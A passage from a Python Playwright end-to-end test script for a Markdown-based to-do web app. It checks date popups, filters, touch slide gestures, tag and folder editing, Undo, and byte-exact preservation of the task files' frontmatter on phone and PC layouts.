    page.evaluate("async () => { for (const [n, t] of [[1, 'Sort ten'], [3, 'Sort errands'], [3, 'Sort untagged'], [-2, 'Sort three']]){ const x = __todo.all().find(y => y.title === t); const d = new Date(); d.setDate(d.getDate() + n); x.due = d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); await __todo.saveTask(x); } __todo.TODAY_OPEN.up = true; __todo.TODAY_OPEN.over = true; __todo.render(); }")
    page.wait_for_timeout(150)
    bg = lambda t: row(page, t).evaluate("r => getComputedStyle(r).backgroundColor")
    greys = ("rgb(10, 13, 17)", "rgb(23, 28, 35)")
    check("R2-29: other days alternate per date (+3 vs +2); one day's tasks share a background", bg("Sort errands") == bg("Sort untagged") != bg("Weekly review") and bg("Weekly review") in greys and bg("Sort errands") in greys, (bg("Sort errands"), bg("Sort untagged"), bg("Weekly review")))
    check("R2-29: date colours: blue later, green today, red overdue", row(page, "Sort ten").locator(".row-date.due-later").count() == 1 and row(page, "Sort one").locator(".row-date.due-today").count() == 1 and row(page, "Sort three").locator(".row-date.due-over").count() == 1
          and row(page, "Sort ten").locator(".row-date").inner_text().strip() == md(D(1)))
    page.screenshot(path=str(SHOTS / "61-phone-today-bands.png"))
    # Details off: no second line; remembered
    page.click("#lv-details"); page.wait_for_timeout(100)
    check("R2-28: Details off hides every second line", page.locator("#rows .row-l2").count() == 0 and page.locator("#rows .row-folder").count() == 0)
    page.screenshot(path=str(SHOTS / "62-phone-today-details-off.png"))
    check("…remembered on this device", page.evaluate("localStorage.getItem('todo.details')") == "false")
    page.click("#lv-details"); page.wait_for_timeout(100)
    check("…Details on shows it again", page.locator("#rows .row-l2").count() > 0)

    # ---- R2-27 filter ----
    before = files()
    page.click("#lv-filter"); page.wait_for_selector("#modal .sh-chip")
    page.screenshot(path=str(SHOTS / "63-phone-filter-popup.png"))
    page.locator("#modal .sh-chip", has_text="bills").click(); page.wait_for_timeout(150)
    page.click("#modal [data-a=done]"); page.wait_for_timeout(100)
    n_all = page.evaluate("() => __todo.all().filter(t => /^\\d{4}-\\d{2}-\\d{2}$/.test(t.due) && t.status !== 'done' && t.status !== 'archived').length")
    n_bills = page.evaluate("() => __todo.all().filter(t => /^\\d{4}-\\d{2}-\\d{2}$/.test(t.due) && t.status !== 'done' && t.status !== 'archived' && t.collections.some(g => g.toLowerCase() === 'bills')).length")
    check("R2-27: a tag filter shows only the tasks with it", set(ttls()) == {"Sort tie", "Sort two", "Sort three"}, ttls())
    check("R2-27: the bar reads 'Filter: bills · N hidden' and the icon shows a count", page.inner_text("#flt-text") == f"Filter: bills · {n_all - n_bills} hidden" and page.inner_text("#lv-filter .lv-cnt") == "1", (page.inner_text("#flt-text"), n_all, n_bills))
    page.click("#lv-filter"); page.locator("#modal .sh-chip", has_text="Rental").click(); page.locator("#modal .sh-chip", has_text="untagged").click(); page.wait_for_timeout(100)
    check("R2-27: any tag AND any folder (bills or untagged, in Rental)", set(ttls()) == {"Quarterly bookkeeping", "Collect rent"}, ttls())
    page.locator("#modal .sh-chip", has_text="Rental").click(); page.locator("#modal .sh-chip", has_text="Sorting").click(); page.wait_for_timeout(100)
    check("…bills or untagged in Sorting", set(ttls()) == {"Sort tie", "Sort two", "Sort three", "Sort untagged"}, ttls())
    page.click("#modal [data-a=done]")
    check("R2-27: the filter is stored on this device", page.evaluate("JSON.parse(localStorage.getItem('todo.filter'))") == {"tags": ["bills", "(untagged)"], "folders": ["Sorting"]} and page.inner_text("#lv-filter .lv-cnt") == "3", page.evaluate("localStorage.getItem('todo.filter')"))
    page.click("#flt-clear"); page.wait_for_timeout(100)
    check("R2-27: ✕ on the bar clears it", page.locator("#flt-bar").is_hidden() and len(ttls()) > 8)
    page.click("#lv-filter"); page.locator("#modal .sh-chip", has_text="errands").first.click(); page.click("#modal [data-a=clear]"); page.wait_for_timeout(100)
    check("R2-27: Clear all in the popup clears it", page.locator("#modal .sh-chip.sh-on").count() == 0 and page.locator("#flt-bar").is_hidden())
    page.click("#modal [data-a=done]")
    # a matching subtask brings its parent along (folder view)
    page.evaluate("async () => { const k = __todo.get('t-s07'); k.collections = ['kid']; await __todo.saveTask(k); __todo.render(); }")
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Home").click(); page.wait_for_timeout(200)
    page.click("#lv-filter")
    check("R2-27: in a folder view the folder section is greyed out", page.locator("#modal .sh-chip:disabled").count() >= 3 and "folder filter applies in the Today view" in page.inner_text("#modal"))
    page.locator("#modal .sh-chip", has_text="kid").click(); page.click("#modal [data-a=done]"); page.wait_for_timeout(100)
    check("R2-27: a matching subtask brings its parent (opened), with '+1 subtask hidden by the filter'", ttls() == ["Solar panel cleaning", "Compare inverter readings"] and page.inner_text(".flt-hid").strip() == "+1 subtask hidden by the filter", (ttls(), page.locator(".flt-hid").all_inner_texts()))
    page.click("#flt-clear"); page.wait_for_timeout(100)
    check("R2-27: filtering writes no file", {k: v for k, v in files().items() if "inverter" not in k} == {k: v for k, v in before.items() if "inverter" not in k})

    # ---- R2-29 date popup: every choice, the calendar, No date, Undo ----
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Today (all folders)").click(); page.wait_for_timeout(200)
    t3 = ids["Sort three"]; d0 = page.evaluate(f"__todo.get('{t3}').due")
    row(page, "Sort three").locator(".row-date").click(); page.wait_for_selector("#modal .sh-opt")
    page.screenshot(path=str(SHOTS / "64-phone-date-popup.png"))
    td = datetime.date.today(); dow = (td.weekday() + 1) % 7

    def plus_month(s):
        import calendar
        y, m, d = map(int, s.split("-")); m += 1; y += m > 12; m = (m - 1) % 12 + 1
        return f"{y}-{m:02d}-{min(d, calendar.monthrange(y, m)[1]):02d}"
    want = [dd(d0, 1), D(0), dd(d0, -1), dd(d0, -7), D(1), dd(d0, 7), D(((8 - dow) % 7) or 7), D(((6 - dow + 7) % 7) or 7), plus_month(d0)]
    opts = page.locator("#modal .sh-grid > .sh-opt[data-a^='set:2']")
    got = opts.evaluate_all("els => els.map(e => e.dataset.a.slice(4))")
    texts = opts.all_inner_texts()
    labels = [x.split("\n")[0].strip() for x in texts]
    check("R2-29: the date popup: ↑ ● ↓ · −1 week · Tomorrow · +1 week · Next Mon · Weekend · +1 month, each giving the date it shows", got == want and labels == ["↑", "●", "↓", "−1 week", "Tomorrow", "+1 week", "Next Mon", "Weekend", "+1 month"]
          and all(md(w) in texts[i] for i, w in enumerate(want)), (got, want, labels))
    page.click("#modal .sh-x"); page.wait_for_timeout(100)
    check("✕ closes it without a change", page.locator("#modal-bg.on").count() == 0 and page.evaluate(f"__todo.get('{t3}').due") == d0)
    row(page, "Sort three").locator(".row-date").click(); page.keyboard.press("Escape"); page.wait_for_timeout(100)
    check("Esc closes it without a change", page.locator("#modal-bg.on").count() == 0 and page.evaluate(f"__todo.get('{t3}').due") == d0)
    row(page, "Sort three").locator(".row-date").click(); page.mouse.click(200, 20); page.wait_for_timeout(100)
    check("a tap outside closes it without a change", page.locator("#modal-bg.on").count() == 0 and page.evaluate(f"__todo.get('{t3}').due") == d0)
    row(page, "Sort three").locator(".row-date").click(); date_choice(page, "+1 month"); page.wait_for_timeout(400)
    check("one tap applies (+1 month) and saves", page.evaluate(f"__todo.get('{t3}').due") == want[8] and f"due: {want[8]}" in page.evaluate(f"__ftxt('{t3}')"))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…with Undo", page.evaluate(f"__todo.get('{t3}').due") == d0)
    row(page, "Sort three").locator(".row-date").click(); page.locator("#modal .sh-opt", has_text="Pick a date").click()
    check("Pick a date… shows a month calendar in the popup", page.locator("#modal .rpk-grid .rpk-day").count() >= 28)
    page.click("#modal [data-a='cm:1']"); page.click("#modal [data-a='cm:-1']"); page.click("#modal [data-a='cm:-1']")
    tgt = page.locator("#modal .rpk-day").nth(9).get_attribute("data-a")[4:]
    page.locator("#modal .rpk-day").nth(9).click(); page.wait_for_timeout(400)
    prev_month = (datetime.date.fromisoformat(d0).replace(day=1) - datetime.timedelta(days=1)).isoformat()[:7]
    check("…paging months and tapping a day sets it", page.evaluate(f"__todo.get('{t3}').due") == tgt and tgt == prev_month + "-10", (tgt, d0))
    page.evaluate(f"async () => {{ const t = __todo.get('{t3}'); t.due = '{d0}'; await __todo.saveTask(t); __todo.render(); }}")
    row(page, "Sort three").locator(".row-date").click(); page.locator('#modal [data-a="set:"]').click(); page.wait_for_timeout(400)
    check("No date removes due: (the row leaves the Today view)", "\ndue:" not in page.evaluate(f"__ftxt('{t3}')") and row(page, "Sort three").count() == 0)
    page.click("#undo-btn"); page.wait_for_timeout(300)
    page.evaluate(f"async () => {{ const t = __todo.get('{t3}'); t.due = '{D(0)}'; t.status = 'done'; t.completed = '{D(0)}'; await __todo.saveTask(t); __todo.S.showDone = true; __todo.render(); }}")
    check("R2-29: a done task's date is grey", row(page, "Sort three").locator(".row-date.due-done").count() == 1)
    page.evaluate(f"async () => {{ const t = __todo.get('{t3}'); t.status = 'open'; t.completed = ''; t.due = '{D(400)}'; await __todo.saveTask(t); __todo.S.showDone = false; __todo.TODAY_OPEN.later = true; __todo.render(); }}")
    check("R2-29: another year's date shows the year", row(page, "Sort three").locator(".row-date").inner_text().strip() == md(D(400)) and md(D(400)).count("/") == 2, row(page, "Sort three").locator(".row-date").inner_text())
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Home'; __todo.render(); }")
    check("R3-4: no date → a grey bell (its date sets a remind date)", row(page, "A deliberately long").locator(".row-date.due-nodue svg").count() == 1)
    # only the due: line changes (CRLF, unknown keys, a comment, quoting kept)
    crlf = "---\r\nid: t-crlf\r\ntitle: 'Odd: file'\r\nstatus: open\r\ncollections: ['1', \"two words\"]   # keep me\r\norder: 2\r\ndue: " + D(0) + "\r\nmystery: [a, b]\r\n---\r\nBody line\r\n- [ ] item\r\n"
    page.evaluate("async t => { await __todo.S.store.create('Home/crlf.md', t); await __todo.poll(true); __todo.render(); }", crlf); page.wait_for_timeout(300)
    row(page, "Odd: file").locator(".row-date").click(); date_choice(page, "Tomorrow"); page.wait_for_timeout(400)
    after = files()["Home/crlf.md"]
    check("R2-29: only the due: line changes (CRLF, unknown keys, quoting, comments, body kept byte for byte)", after == crlf.replace("due: " + D(0), "due: " + D(1)), repr(after))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…and Undo puts the same bytes back", files()["Home/crlf.md"] == crlf, repr(files()["Home/crlf.md"]))
    blk = "---\nid: t-blk\ntitle: Block list\nstatus: open\ncollections:\n  - a, b\n  - c\norder: 3\n---\n"
    page.evaluate("async t => { await __todo.S.store.create('Home/blk.md', t); await __todo.poll(true); __todo.render(); }", blk); page.wait_for_timeout(300)
    page.evaluate("async () => { const t = __todo.get('t-blk'); __todo.S.details = true; __todo.render(); }")
    row(page, "Block list").locator(".row-tags").click(); page.locator("#modal .sh-chip", has_text="repairs").first.click(); page.wait_for_timeout(300); page.click("#modal [data-a=done]")
    bt = files()["Home/blk.md"]
    check("R2-30: a block-list tag holding a comma stays one tag when the line is rewritten", page.evaluate("t => __todo.parseTask('x.md', t, 'v').collections", bt) == ["a, b", "c", "repairs"] and bt.startswith("---\nid: t-blk\ntitle: Block list\nstatus: open\ncollections: [") and bt.endswith("\norder: 3\n---\n"), bt)

    # ---- R2-29 / R2-30 gestures on the phone (real touch events) ----
    touch = r226_touch(ctx, page)
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Sorting'; __todo.render(); }"); page.wait_for_timeout(150)
    t1 = ids["Sort one"]; d1 = page.evaluate(f"__todo.get('{t1}').due")
    bubble = r226_slide(page, touch, row(page, "Sort one").locator(".row-date"), -2 * 26 - 8, before_end=lambda: (page.inner_text("#lv-bubble"), page.evaluate("[...document.querySelectorAll('.row-hold')].length")))
    check("hold 450 ms then slide up 2 steps → +2 days (saved)", page.evaluate(f"__todo.get('{t1}').due") == dd(d1, 2) and f"due: {dd(d1, 2)}" in page.evaluate(f"__ftxt('{t1}')"), page.evaluate(f"__todo.get('{t1}').due"))
    check("…the bubble showed the new date and '+2 days' while it flashed", "+2 days" in bubble[0] and bubble[1] == 1, bubble)
    check("…the popup didn't open after the lift-off", page.locator("#modal-bg.on").count() == 0)
    r226_slide(page, touch, row(page, "Sort one").locator(".row-date"), 3 * 26 + 8)
    check("slide down 3 steps → 3 days earlier", page.evaluate(f"__todo.get('{t1}').due") == dd(d1, -1))
    fbefore = page.evaluate(f"__ftxt('{t1}')")
    r226_slide(page, touch, row(page, "Sort one").locator(".row-date"), 0)
    check("hold and let go without sliding (back at the start) → no change", page.evaluate(f"__ftxt('{t1}')") == fbefore and "No change" in page.inner_text("#toast"))
    r226_slide(page, touch, row(page, "Sort one").locator(".row-date"), 40, hold_ms=100)
    check("moving before the hold is a scroll, not a slide", page.evaluate(f"__ftxt('{t1}')") == fbefore)
    page.wait_for_timeout(600)
    row(page, "Sort one").locator(".row-date").tap(); page.wait_for_timeout(200)
    check("a tap on the date opens the popup", page.locator("#modal .sh-opt").count() >= 9)
    page.click("#modal [data-a=cancel]")
    check("the checkbox isn't affected by any of it", page.evaluate(f"__todo.get('{t1}').status") == "open")
    # the list doesn't scroll during a slide (and pull to refresh stays shut at the top)
    page.evaluate("async () => { for (let i = 0; i < 14; i++) await __mk('Filler ' + i, 'Sorting', [], 20 + i, ''); __todo.render(); }"); page.wait_for_timeout(200)
    page.evaluate("() => { document.querySelector('#scroller').scrollTop = 0; }")
    ptr = r226_slide(page, touch, row(page, "Sort two").locator(".row-date"), 2 * 26 + 8, before_end=lambda: page.evaluate("[document.querySelector('#scroller').scrollTop, document.querySelector('#ptr').offsetHeight]"))
    check("…sliding down at the top: no scroll, no pull to refresh", ptr == [0, 0], ptr)
    page.evaluate("() => { document.querySelector('#scroller').scrollTop = 120; }"); page.wait_for_timeout(100)
    el = page.locator("#rows .row", has=page.locator(".ttl", has_text="Filler 3")).locator(".row-date")
    st = r226_slide(page, touch, el, -3 * 26 - 8, before_end=lambda: page.evaluate("document.querySelector('#scroller').scrollTop"))
    check("…sliding up mid-list: scrollTop unchanged during the slide", st == 120 and page.evaluate("document.querySelector('#scroller').scrollTop") == 120, st)
    # number slide on the tags
    t3b = ids["Sort three"]
    page.evaluate(f"async () => {{ const t = __todo.get('{t3b}'); t.due = ''; await __todo.saveTask(t); __todo.render(); }}")
    f3 = page.evaluate(f"__ftxt('{t3b}')")
    nb = r226_slide(page, touch, row(page, "Sort three").locator(".row-tags"), -2 * 26 - 8, before_end=lambda: page.inner_text("#lv-bubble"))
    f3b = page.evaluate(f"__ftxt('{t3b}')")
    check("R2-30: slide up 2 steps on the tags: number 3 → 1 (only that tag; only the collections: line changes)", page.evaluate(f"__todo.get('{t3b}').collections") == ["1", "bills"]
          and f3b == f3.replace("collections: ['3', bills]", "collections: ['1', bills]"), (f3, f3b))
    check("…the bubble said where it lands", "Number 1" in nb and ("below" in nb or "at the top" in nb), nb)
    te = ids["Sort errands"]; fe = page.evaluate(f"__ftxt('{te}')")
    r226_slide(page, touch, row(page, "Sort errands").locator(".row-tags"), 26 + 8)
    check("R2-30: a task without a number gets the next after the highest among its peers on the first step (10 → one step down = 11; Geoff 2026-12-22)", page.evaluate(f"__todo.get('{te}').collections") == ["11", "ERRANDS"]
          and page.evaluate(f"__ftxt('{te}')") == fe.replace("collections: [ERRANDS]", "collections: ['11', ERRANDS]"), page.evaluate(f"__ftxt('{te}')"))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…pure: no number, peers up to 1: down 1 = 2, down 2 = 3, up 1 = 2, up 2 = 1; with a number 3: down 1 = 4, up 1 = 2",
          page.evaluate("[[null,2,-1],[null,2,-2],[null,2,1],[null,2,2],[null,2,5],[3,3,-1],[3,3,1]].map(([num, base, steps]) => __todo.numAt({ num, base, steps })).join()") == "2,3,2,1,1,4,2")
    check("…Undo takes it back", page.evaluate(f"__todo.get('{te}').collections") == ["ERRANDS"] and page.evaluate(f"__ftxt('{te}')") == fe)
    # the bubble screenshot
    b = row(page, "Sort ten").locator(".row-date").bounding_box(); x, y = b["x"] + b["width"] / 2, b["y"] + b["height"] / 2
    touch("touchStart", x, y); page.wait_for_timeout(600); touch("touchMove", x, y - 30); touch("touchMove", x, y - 60); page.wait_for_timeout(100)
    page.screenshot(path=str(SHOTS / "65-phone-hold-slide-bubble.png")); touch("touchEnd"); page.wait_for_timeout(400)
    page.click("#undo-btn"); page.wait_for_timeout(300)

    # ---- R2-26 long-press in By tags; R2-30 tag editor and folder picker ----
    page.click("#lv-sort [data-v=tags]"); page.wait_for_timeout(100)
    b = row(page, "Sort two").locator(".ttl").bounding_box(); touch("touchStart", b["x"] + 30, b["y"] + 10); page.wait_for_timeout(600); touch("touchEnd"); page.wait_for_timeout(100)
    check("R2-26: in By tags a long-press says to switch to Manual (no drag)", "switch to Manual" in page.inner_text("#toast") and page.locator("#drag-ghost").count() == 0, page.inner_text("#toast"))
    page.wait_for_timeout(500)
    tt = ids["Sort ten"]; ft = page.evaluate(f"__ftxt('{tt}')")
    row(page, "Sort ten").locator(".row-tags").tap(); page.wait_for_selector("#modal .sh-chip")
    page.screenshot(path=str(SHOTS / "66-phone-tag-editor.png"))
    page.locator("#modal .sh-chip", has_text="bills").first.click(); page.wait_for_timeout(300)
    check("R2-30: a chip adds the tag and saves at once (only the collections: line)", page.evaluate(f"__todo.get('{tt}').collections") == ["10", "bills"]
          and page.evaluate(f"__ftxt('{tt}')") == ft.replace("collections: ['10']", "collections: ['10', bills]") and page.locator("#modal .sh-chip.sh-on", has_text="bills").count() == 1, page.evaluate(f"__ftxt('{tt}')"))
    page.locator("#modal .sh-chip", has_text="bills").first.click(); page.wait_for_timeout(300)
    check("…tapping it again removes it", page.evaluate(f"__todo.get('{tt}').collections") == ["10"] and page.evaluate(f"__ftxt('{tt}')") == ft)
    page.fill("#sh-newtag", "#Urgent"); page.press("#sh-newtag", "Enter"); page.wait_for_timeout(300)
    check("R2-30: New tag: a typed # is dropped", page.evaluate(f"__todo.get('{tt}').collections") == ["10", "Urgent"] and "Urgent]" in page.evaluate(f"__ftxt('{tt}')") and "#" not in page.evaluate(f"__ftxt('{tt}')").split("---")[1])
    page.fill("#sh-newtag", "x]"); page.press("#sh-newtag", "Enter"); page.wait_for_timeout(300)
    txt = page.evaluate(f"__ftxt('{tt}')")
    check("R2-30: a tag with [ ] , { } is quoted inside the list, so the file still reads back the same", page.evaluate("t => __todo.parseTask('x.md', t, 'v').collections", txt) == ["10", "Urgent", "x]"] and not page.evaluate("t => __todo.parseTask('x.md', t, 'v').readonly", txt), txt)
    page.locator("#modal .sh-chip.sh-on", has_text="x]").click(); page.wait_for_timeout(300)
    page.locator("#modal [data-a^='only:']", has_text="Urgent").click(); page.wait_for_timeout(150)
    check("R2-30: Show only tasks with: sets the filter", page.evaluate("__todo.S.flt.tags") == ["urgent"] and ttls() == ["Sort ten"] and page.locator("#modal-bg.on").count() == 0, ttls())
    page.click("#flt-clear"); page.wait_for_timeout(100)
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Today (all folders)").click(); page.wait_for_timeout(200)
    page.evaluate("async () => { const s = __todo.get('t-s05'); const d = new Date(); s.due = d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); await __todo.saveTask(s); __todo.render(); }")
    fam = ["solar-panel-cleaning.md", "get-quotes.md", "compare-inverter-readings.md", "export-readings-csv.md"]
    row(page, "Solar panel cleaning").locator(".row-folder").tap(); page.wait_for_selector("#modal .sh-opt")
    page.screenshot(path=str(SHOTS / "67-phone-folder-picker.png"))
    check("R2-30: the folder picker: Open Home, then Move to every other folder (Home ticked)", page.locator("#modal .sh-go").inner_text().strip() == "Open Home" and page.locator("#modal .sh-cur").inner_text().strip() == "✓ Home"
          and "3 subtasks move with it" in page.inner_text("#modal .sh-sub"))
    page.locator("#modal .sh-opt", has_text="Rental").click(); page.wait_for_timeout(600)
    fs = files()
    check("R2-30: Move to moves the whole family into the folder", all(("Rental/" + n) in fs and ("Home/" + n) not in fs for n in fam), [k for k in fs if any(n in k for n in fam)])
    check("…with Undo", page.locator("#undo.on").count() == 1 and "Rental" in page.inner_text("#undo-msg"))
    page.click("#undo-btn"); page.wait_for_timeout(600)
    fs = files()
    check("…Undo moves the family back", all(("Home/" + n) in fs for n in fam), [k for k in fs if any(n in k for n in fam)])
    row(page, "Solar panel cleaning").locator(".row-folder").tap(); page.locator("#modal .sh-go").click(); page.wait_for_timeout(200)
    check("R2-30: Open <folder> jumps to that folder", page.inner_text("#list-label") == "Home" and page.evaluate("__todo.S.view") == "list")
    # editor Tags: suggestions, # dropped
    row(page, "A deliberately long").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("R2-26: the editor says Tags (not Collections)", "Tags" in page.inner_text("#drawer .d-fields") and "Collections" not in page.inner_text("#drawer .d-fields"))
    page.click("#f-coll"); page.keyboard.type("bil"); page.wait_for_timeout(100)
    sug = page.locator("#f-tag-sug .tag-sug").all_inner_texts()
    check("R2-26: the Tags box suggests tags in use, with counts", any(x.startswith("bills") for x in sug), sug)
    page.locator("#f-tag-sug .tag-sug", has_text="bills").click(); page.keyboard.type("#now"); page.wait_for_timeout(100)
    page.click("#d-saveclose"); page.wait_for_timeout(400)
    check("R2-26: a typed #now is saved as now", page.evaluate("__todo.get('t-s18').collections") == ["bills", "now"] and "collections: [bills, now]" in files()["Home/long-title-example.md"], files()["Home/long-title-example.md"][:200])
    # after a reload (the demo data starts fresh): By tags, Details off and a filter are all still there
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Home'; __todo.render(); }")
    page.click("#lv-sort [data-v=tags]"); page.click("#lv-details")
    page.click("#lv-filter"); page.locator("#modal .sh-chip", has_text="repairs").click(); page.click("#modal [data-a=done]"); page.wait_for_timeout(100)
    page.reload(); page.wait_for_selector("#flt-bar:not([hidden])")
    check("after a reload: the sort, Details off and the filter are remembered", page.locator("#lv-sort [data-v=tags].lv-on").count() == 1 and page.locator("#rows .row-l2").count() == 0
          and page.get_attribute("#lv-details", "aria-pressed") == "false" and ttls() == ["Fix gate latch"] and "Filter: repairs" in page.inner_text("#flt-text"), ttls())
    page.click("#flt-clear"); page.click("#lv-details")
    check("R2-26 … R2-30 (phone): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- PC: arrows, mouse drag and click, R2-31 outside click, R2-32 rename ----------
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.view2": "due"}) + MK_JS)
    page.goto(APP); page.wait_for_selector(".row")
    files = lambda: {k: v["text"] for k, v in page.evaluate("() => Object.fromEntries([...__todo.S.store.files].map(([k, v]) => [k, { text: v.text }]))").items()}
    page.evaluate("() => { __todo.TODAY_OPEN.up = true; __todo.TODAY_OPEN.over = true; __todo.render(); }"); page.wait_for_timeout(100)
    page.screenshot(path=str(SHOTS / "68-pc-today.png"))
    rh = row(page, "Replace HVAC filter"); ro = row(page, "Fix gate latch")
    check("R2-29 PC: compact ↑ ● ↓ in that order next to the date (● hidden on today's rows)", ro.locator(".row-arr .qbtn").all_inner_texts() == ["↑", "●", "↓"] and rh.locator(".row-arr .qhide").count() == 1)
    w = ro.locator(".row-arr").bounding_box()["width"]
    check("…about 45 px for all three", 40 <= w <= 52, w)
    fx = lambda: page.evaluate("__todo.get('t-s03').due")
    da = fx()
    ro.locator("[data-act=q-up]").click(); ro.locator("[data-act=q-up]").click(); ro.locator("[data-act=q-down]").click(); ro.locator("[data-act=q-up]").click()
    page.wait_for_timeout(1100)
    check("R2-14 PC: ↑ ↑ ↓ ↑ quickly: 2 days later from its due date, saved once", fx() == dd(da, 2) and f"due: {dd(da, 2)}" in files()["Home/fix-gate-latch.md"], (da, fx()))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…Undo goes back to the date before the first click", fx() == da)
    # mouse drag on the date: 6 px dead zone, no hold
    db = row(page, "Fix gate latch").locator(".row-date").bounding_box(); x, y = db["x"] + db["width"] / 2, db["y"] + db["height"] / 2
    page.mouse.move(x, y); page.mouse.down(); page.mouse.move(x, y - 4); page.mouse.move(x, y - 6 - 26 * 3 - 10, steps=20); page.mouse.up(); page.wait_for_timeout(700)
    check("R2-29 PC: dragging the date up 3 steps → 3 days later, no popup", fx() == dd(da, 3) and page.locator("#modal-bg.on").count() == 0, fx())
    db = row(page, "Fix gate latch").locator(".row-date").bounding_box(); x, y = db["x"] + db["width"] / 2, db["y"] + db["height"] / 2
    page.mouse.move(x, y); page.mouse.down(); page.mouse.move(x, y + 3); page.mouse.up(); page.wait_for_timeout(200)
    check("R2-29 PC: a click (within the dead zone) opens the popup", page.locator("#modal .sh-opt").count() >= 9)
    page.screenshot(path=str(SHOTS / "69-pc-date-popup.png"))
    page.click("#modal [data-a=cancel]")
    page.click("#undo-btn"); page.wait_for_timeout(300)
    tb = row(page, "Fix gate latch").locator(".row-tags").bounding_box(); x, y = tb["x"] + tb["width"] / 2, tb["y"] + tb["height"] / 2
    page.mouse.move(x, y); page.mouse.down(); page.mouse.move(x, y + 6 + 26 + 10, steps=20); page.mouse.up(); page.wait_for_timeout(700)
    cs = page.evaluate("__todo.get('t-s03').collections")
    check("R2-30 PC: dragging the tags down gives a number", len(cs) == 2 and cs[0].isdigit() and "repairs" in cs, cs)
    row(page, "Fix gate latch").locator(".row-tags").click(); page.wait_for_selector("#modal .sh-chip")
    page.screenshot(path=str(SHOTS / "70-pc-tag-editor.png"))
    page.click("#modal .sh-x")
    row(page, "Fix gate latch").locator(".row-folder").click(); page.wait_for_selector("#modal .sh-go")
    page.screenshot(path=str(SHOTS / "71-pc-folder-picker.png"))
    page.click("#modal [data-a=cancel]")
    page.click("#lv-filter"); page.wait_for_selector("#modal .sh-chip")
    page.screenshot(path=str(SHOTS / "72-pc-filter-popup.png"))
    page.click("#modal [data-a=done]")
    page.click("#lv-info"); page.wait_for_timeout(100)
    check("ⓘ explains sort, filter, Details and the gestures (PC wording)", all(w in page.inner_text("#lv-tip") for w in ["Sort · Tags", "Filter", "Details", "drag it up", "Folder name"]))
    page.mouse.click(300, 760); page.wait_for_timeout(100)
    check("…and closes on a click elsewhere", page.locator("#lv-tip").is_hidden())
    # R2-31: click outside the editor
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Home'; __todo.render(); }"); page.wait_for_timeout(150)
    page.screenshot(path=str(SHOTS / "73-pc-folder.png"))
    row(page, "Fix gate latch").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.mouse.click(200, 700); page.wait_for_timeout(300)
    check("R2-31: a click on the list area closes the editor (no changes)", page.locator("#drawer.open").count() == 0)
    row(page, "Fix gate latch").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Fix gate latch now"); page.mouse.click(200, 700); page.wait_for_timeout(200)
    check("R2-31: with unsaved changes it asks: Keep editing / Discard / Save", [x.strip() for x in page.locator("#modal .btns button").all_inner_texts()] == ["Keep editing", "Discard", "Save"])
    page.click("#modal [data-a=cancel]"); page.wait_for_timeout(100)
    check("…Keep editing keeps it open with the change", page.locator("#drawer.open").count() == 1 and page.input_value("#f-title") == "Fix gate latch now")
    page.mouse.click(200, 700); page.click("#modal [data-a=discard]"); page.wait_for_timeout(300)
    check("…Discard closes it unsaved", page.locator("#drawer.open").count() == 0 and "title: Fix gate latch\n" in files()["Home/fix-gate-latch.md"])
    row(page, "Fix gate latch").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Fix gate latch soon"); page.mouse.click(200, 700); page.click("#modal [data-a=save]"); page.wait_for_timeout(400)
    check("…Save saves and closes", page.locator("#drawer.open").count() == 0 and "title: Fix gate latch soon" in files()["Home/fix-gate-latch.md"])
    row(page, "Fix gate latch").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    row(page, "Solar panel cleaning").locator(".ttl").click(position={"x": 30, "y": 10}); page.wait_for_timeout(300)
    check("R2-31: clicking another task's row switches to it", page.locator("#drawer.open").count() == 1 and page.evaluate("__todo.S.editing") == "t-s05")
    tb = page.locator("#f-title").bounding_box()
    page.mouse.move(tb["x"] + tb["width"] - 5, tb["y"] + tb["height"] / 2); page.mouse.down(); page.mouse.move(200, 700, steps=8); page.mouse.up(); page.wait_for_timeout(200)
    check("R2-31: a text selection that ends outside doesn't close it", page.locator("#drawer.open").count() == 1)
    page.evaluate("() => document.querySelector('#rows .row .row-more').click()"); page.wait_for_timeout(100)
    check("(a row menu is open)", page.locator("#pop.on").count() == 1)
    page.mouse.click(200, 700); page.wait_for_timeout(200)
    check("R2-31: a click that closes a popup menu doesn't also close the editor", page.locator("#drawer.open").count() == 1 and page.locator("#pop.on").count() == 0)
    page.click("#d-close"); page.wait_for_timeout(200)
    # R2-32: rename the file to match the title (demo), clash, demote link
    page.evaluate("() => __todo.openDrawer('t-s05')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    page.click("#d-more"); page.wait_for_timeout(100)
    check("R2-32: ⋯ says the name already matches (no rename offered)", page.locator("#pop button", has_text="Rename").count() == 0 and "matches the title" in page.inner_text("#pop").lower())
    page.keyboard.press("Escape"); page.click("#d-close"); page.wait_for_timeout(150)
    page.evaluate("async () => { const t = __todo.get('t-s04'); t.title = 'Buy a better hinge'; await __todo.saveTask(t); __todo.S.showArchived = true; __todo.render(); }")
    page.evaluate("() => __todo.openDrawer('t-s04')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    raw = files()["Home/buy-replacement-hinge.md"]; gate0 = files()["Home/fix-gate-latch.md"]
